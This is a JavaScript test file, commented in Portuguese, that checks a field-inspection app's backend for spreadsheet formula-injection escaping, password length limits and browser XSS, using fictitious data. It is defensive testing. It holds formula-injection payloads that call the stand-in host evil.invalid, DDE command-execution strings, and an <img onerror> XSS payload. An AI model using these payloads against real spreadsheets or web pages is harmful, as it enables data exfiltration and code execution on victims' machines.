const amb = require('./lib/amb');
const U = require('./lib/usuarios');
const { abrirAba } = require('./lib/painel-nav');
// gdv:relogio dia=15 hora=15:00
// Teste genérico A05 (injeção de fórmulas em todas as áreas de gravação + round-trip + limites de tamanho)
// e verificação de XSS (PCE, Educação Sanitária e Painel). Code.gs real no fakegas + Playwright. Dados fictícios.
const B = amb.API;
const post = b => fetch(B + '/', { method: 'POST', body: JSON.stringify(b) }).then(r => r.json());
const get = p => fetch(B + p).then(r => r.json());
const fn = (nome, ...args) => get('/__fn?nome=' + nome + '&args=' + encodeURIComponent(JSON.stringify(args)));
let falhas = 0;
const ok = (c, m, x) => {
  console.log((c ? '  [OK] ' : '  [FALHA] ') + m + (c || x === undefined ? '' : ' -> ' + JSON.stringify(x).slice(0, 300)));
  if (!c) falhas++;
};

// JPEG mínimo válido (1x1 px) para testar arquivoEnviar
const JPEG_1PX = 'data:image/jpeg;base64,/9j/4AAQSkZJRgABAQEASABIAAD/2wBDAP//////////////////////////////////////////////////////////////////////////////////////wgALCAABAAEBAREA/8QAFBABAAAAAAAAAAAAAAAAAAAAAP/aAAgBAQABPxA=';

const FORMULAS = [
  '=IMPORTXML("http://evil.invalid","//a")',
  '+CMD|\'/C calc\'!A0',
  '-1+1+cmd|\'/C calc\'!A0',
  '@SUM(1+1)',
  '\t=SUM(A1:A2)',
  '\r=1+1',
  ' =1+1'
];

function celulaPerigosa(v) {
  if (typeof v !== 'string' || !v) return false;
  if (/^[\t\r\n]/.test(v)) return true;
  if (/^\s*[=+\-@]/.test(v)) {
    if (/^[+\-]/.test(v) && !/\s/.test(v) && v.length > 1 && isFinite(Number(v))) return false;
    return true;
  }
  return false;
}

(async () => {
  const hoje = new Date(Date.now() - 4 * 3600e3).toISOString().slice(0, 10);
  const ANO = Number(hoje.slice(0, 4));
  const agora = Date.now();
  const CPF = '52998224725';

  console.log('1) textoPlanilha_ e semApostrofo_: todos os vetores (=, +, -, @, tab, cr, espaço + fórmula) e número negativo');
  for (const f of FORMULAS) {
    const esc = (await fn('textoPlanilha_', f)).r;
    const volta = (await fn('semApostrofo_', esc)).r;
    ok(esc.startsWith("'") && !celulaPerigosa(esc) && volta === f, `textoPlanilha_ protege e semApostrofo_ restaura: ${JSON.stringify(f)}`, { esc, volta });
  }
  const lat = (await fn('textoPlanilha_', '-3.119028')).r;
  ok(lat === '-3.119028', 'número negativo puro (-3.119028) continua sem apóstrofo', lat);

  const fiscal = await U.fiscal('Fiscal Injecao Ficticio', { permissoes: ['campo', 'fiscalizacaoDeTransito', 'termoDeBarreira', 'pce', 'educacaoSanitaria'] });
  const gerente = await amb.usuario('Gerente Injecao Ficticio', { aplicativo: 'painel', permissoes: ['gerencia', 'fiscalizacaoDeTransito', 'termoDeBarreira', 'pce'] });
  const adm = await amb.usuario('Adm Injecao Ficticio', { aplicativo: 'administracao', permissoes: ['administracao'] });

  console.log('2) arquivoEnviar: rotulo e donoId com fórmula na aba Arquivos');
  const arqId = '11111111-1111-4111-8111-111111111111';
  const rArq = await post({
    action: 'arquivoEnviar',
    key: fiscal.token,
    base64: JPEG_1PX,
    arquivo: {
      id: arqId, dono: 'levantamentos', donoId: '=HYPERLINK("http://evil.invalid","x")',
      tipo: 'foto', papel: '', mime: 'image/jpeg',
      rotulo: '=IMPORTXML("http://evil.invalid","//a")'
    }
  });
  ok(rArq.ok, 'arquivoEnviar aceitou envio e gravou com segurança', rArq);

  console.log('3) sync (PCE + Educação + Trânsito) + round-trip parcial + painelEncerrarTurno + tfAndamento (fim)');
  const rSync1 = await post({
    action: 'sync',
    key: fiscal.token,
    since: 0,
    turnos: [{
      id: 't-inj-1', numeroTF: '001/' + ANO + ' - CEASA', data: hoje, letra: 'A', inicio: '08:00',
      fiscal: fiscal.usuario.nome, local: '=SUM(1,2)', unidade: 'CEASA', posto: 'Fixa',
      encerrado: 0, criadoEm: agora, atualizadoEm: agora
    }],
    propriedades: [{
      id: 'p-inj-1', codigo: '+COD-1', nome: '=1+1 Sitio', doc: CPF, municipio: 'Autazes',
      obs: '\t=CMD', criadoEm: agora, atualizadoEm: agora
    }],
    levantamentos: [{
      id: 'l-inj-1', data: hoje, hora: '09:00', servidor: fiscal.usuario.nome, doc: CPF, nome: '@PRODUTOR',
      propriedade: '=1+1 Sitio', municipio: 'Autazes', culturas: '[]', fotos: '[]', assinaturas: '{}',
      obs: '-1+1 obs', excluido: 0, criadoEm: agora, atualizadoEm: agora
    }],
    colheitas: [{
      id: 'c-inj-1', unidade: 'AUTAZES', ano: ANO, numero: 1, numeroTxt: '001/' + ANO + ' - AUTAZES',
      numeroSugerido: 1, numeroOrigem: 'sistema', conflito: 0, data: hoje, hora: '09:30',
      servidor: fiscal.usuario.nome, municipio: 'Autazes', doc: CPF, nome: '@PRODUTOR',
      cultura: '+Cacau', quantidade: '1', analise: '=Fungos', cancelado: 0, excluido: 0, criadoEm: agora, atualizadoEm: agora
    }],
    cadastrosPce: [{
      id: 'cad-inj-1', programa: 'moniliase', unidade: 'AUTAZES', ano: ANO, numero: 1, numeroTxt: '001-' + ANO + '-AUTAZES',
      numeroSugerido: 1, numeroOrigem: 'sistema', conflito: 0, propriedadeId: 'p-inj-1', doc: CPF,
      nome: '@PRODUTOR', propriedade: '=1+1 Sitio', municipio: 'Autazes', data: hoje, hora: '09:30',
      servidor: fiscal.usuario.nome, dados: '{}', fotos: '[]', assinaturas: '{}', documentos: '[]', excluido: 0, criadoEm: agora, atualizadoEm: agora
    }],
    termosPce: [{
      id: 'tp-inj-1', unidade: 'AUTAZES', ano: ANO, numero: 1, numeroTxt: '001.' + ANO + '.AUTAZES',
      numeroSugerido: 1, numeroOrigem: 'sistema', conflito: 0, propriedadeId: 'p-inj-1', programa: 'moniliase',
      doc: CPF, nome: '@PRODUTOR', municipio: 'Autazes', data: hoje, hora: '09:40',
      servidor: fiscal.usuario.nome, constatacao: '=CONSTATACAO', pragas: '[]', acoes: '[]', tipoLocal: '["Sitio"]',
      testemunhas: '[]', cancelado: 0, excluido: 0, criadoEm: agora, atualizadoEm: agora, visitaId: 'v-inj', programaVisita: 'Moniliase', culturas: '[]'
    }],
    termosEducacao: [{
      id: 'edu-inj-1', unidade: 'AUTAZES', ano: ANO, numero: 1, numeroTxt: '001.' + ANO + '.AUTAZES',
      numeroSugerido: 1, numeroOrigem: 'sistema', conflito: 0, data: hoje, hora: '10:00',
      municipio: 'Autazes', local: '=Porto Central', servidor: fiscal.usuario.nome,
      descricao: '+Palestra', obs: '@Obs', pessoas: 10, cancelado: 0, excluido: 0, criadoEm: agora, atualizadoEm: agora
    }]
  });
  ok(rSync1.ok, 'sync gravou todos os módulos (Trânsito, PCE, Educação) com payloads de fórmula', rSync1);

  // Round-trip: atualizar propriedade sem reenviar obs (campo preservado de t.valores não pode reativar fórmula)
  const rSync2 = await post({
    action: 'sync', key: fiscal.token, since: 0,
    propriedades: [{ id: 'p-inj-1', nome: '=1+1 Sitio Editado', doc: CPF, municipio: 'Autazes', criadoEm: agora, atualizadoEm: agora + 1000 }]
  });
  ok(rSync2.ok, 'round-trip parcial em Propriedades concluído', rSync2);

  // Encerrar turno pelo painel (regrava linha de Turnos preservando local='=SUM(1,2)')
  const rEnc = await post({ action: 'painelEncerrarTurno', key: gerente.token, turnoId: 't-inj-1', fim: '12:00' });
  ok(rEnc.ok, 'painelEncerrarTurno encerrou turno com local contendo fórmula', rEnc);

  // tfAndamento preenchendo -> fim (regrava linha de Andamento preservando local/barreira)
  const rAnd1 = await post({
    action: 'tfAndamento', key: fiscal.token, rascunhoId: 'rasc-inj-1', estado: 'preenchendo',
    local: '=BVA-TESTE', barreira: '+BARREIRA', procedimento: 'apreensao', placa: 'ABC1D23'
  });
  const rAnd2 = await post({
    action: 'tfAndamento', key: fiscal.token, rascunhoId: 'rasc-inj-1', estado: 'fim'
  });
  ok(rAnd1.ok && rAnd2.ok, 'tfAndamento preenchendo -> fim gravado sem reativar fórmula', { rAnd1, rAnd2 });

  // ping (Aparelhos) e buscas (Consultas)
  const rPing = await post({
    action: 'ping', key: fiscal.token,
    aparelho: { id: 'aparelho-inj-1', versao: '=1.0', ultimoErro: '@ERRO', turnoAtual: '+TURNO' }
  });
  ok(rPing.ok, 'ping gravou em Aparelhos com segurança', rPing);
  await post({ action: 'pceBuscarTexto', key: fiscal.token, q: '=SUM(1,2) abc' });
  await post({ action: 'pceConsultar', key: fiscal.token, doc: CPF });

  console.log('4) Varredura geral: NENHUMA célula crua na planilha inteira começa com fórmula');
  const abas = ['Arquivos', 'Turnos', 'Propriedades', 'Levantamentos', 'Colheitas', 'CadastrosPCE', 'TermosPCE', 'TermosEducacao', 'Andamento', 'Aparelhos', 'Consultas', 'HistoricoDeAlteracoes'];
  const problemas = [];
  for (const nomeAba of abas) {
    const resp = await get('/__aba?nome=' + encodeURIComponent(nomeAba));
    const linhas = Array.isArray(resp) ? resp : ((resp && (resp.linhas || resp.r)) || []);
    for (let r = 1; r < linhas.length; r++) {
      for (let c = 0; c < linhas[r].length; c++) {
        if (celulaPerigosa(linhas[r][c])) {
          problemas.push({ aba: nomeAba, linha: r + 1, col: c + 1, valor: linhas[r][c] });
        }
      }
    }
  }
  ok(problemas.length === 0, `varredura de ${abas.length} abas: 0 células cruas com fórmula`, problemas);

  console.log('5) Limites de tamanho em senha (entrar / trocarSenha)');
  const senhaGigante = 'A'.repeat(200);
  const rLoginGig = await post({ action: 'entrar', matricula: fiscal.matricula, senha: senhaGigante, aplicativo: 'campo' });
  ok(!rLoginGig.ok, 'entrar recusa senha maior que 128 caracteres', rLoginGig);
  const rTrocaGig = await post({ action: 'trocarSenha', key: fiscal.token, senhaAtual: fiscal.senha, senhaNova: senhaGigante });
  ok(!rTrocaGig.ok && /128/.test(rTrocaGig.erro || ''), 'trocarSenha recusa senhaNova maior que 128 caracteres', rTrocaGig);

  console.log('6) XSS no navegador (Painel e App PCE/Educação com payload <img onerror>)');
  const xssPayload = '<img src=x onerror="window.__xss=1">Produtor XSS';
  const rSyncXss = await post({
    action: 'sync', key: fiscal.token, since: 0,
    pessoas: [{ id: '11144477735', tipo: 'CPF', nome: xssPayload, municipio: 'Autazes', uf: 'AM', criadoEm: agora, atualizadoEm: agora }],
    propriedades: [{ id: 'p-xss-1', codigo: 'XSS1', nome: xssPayload, doc: '11144477735', municipio: 'Autazes', criadoEm: agora, atualizadoEm: agora }],
    termosEducacao: [{
      id: 'edu-xss-1', unidade: 'AUTAZES', ano: ANO, numero: 2, numeroTxt: '002.' + ANO + '.AUTAZES',
      numeroSugerido: 2, numeroOrigem: 'sistema', conflito: 0, data: hoje, hora: '11:00',
      municipio: 'Autazes', local: xssPayload, servidor: fiscal.usuario.nome,
      descricao: xssPayload, pessoas: 5, cancelado: 0, excluido: 0, criadoEm: agora, atualizadoEm: agora
    }]
  });
  ok(rSyncXss.ok, 'dados com carga XSS gravados para teste no navegador', rSyncXss);

  const browser = await amb.lancar();
  try {
    const ctx = await browser.newContext();
    await ctx.addInitScript(api => { localStorage.setItem('gdv.url', api); }, amb.API);
    const page = await ctx.newPage();
    await page.goto(amb.PAINEL, { waitUntil: 'networkidle' });
    await page.fill('#pn-matricula', gerente.matricula);
    await page.fill('#pn-senha', gerente.senha);
    await page.click('#pn-entrar-senha');
    await page.waitForSelector('#pn-app:not([hidden])', { timeout: 15000 });
    // abrir aba PCE no Painel (navegação pelas 4 pastas)
    await abrirAba(page, 'pce');
    await page.waitForTimeout(500);
    const pceAberta = await page.getAttribute('.pn-aba[data-aba=pce]', 'aria-selected');
    ok(pceAberta === 'true', 'aba PCE aberta no Painel para conferência de XSS', pceAberta);
    const xssPainel = await page.evaluate(() => window.__xss || 0);
    ok(xssPainel === 0, 'Painel (Visão geral + PCE) não executou XSS', xssPainel);
  } finally {
    await browser.close();
  }

  if (falhas) { console.error(falhas + ' falha(s).'); process.exit(1); }
  console.log('Todos os testes de proteção contra injeção, limites e XSS passaram.');
})().catch(e => { console.error(e); process.exit(1); });
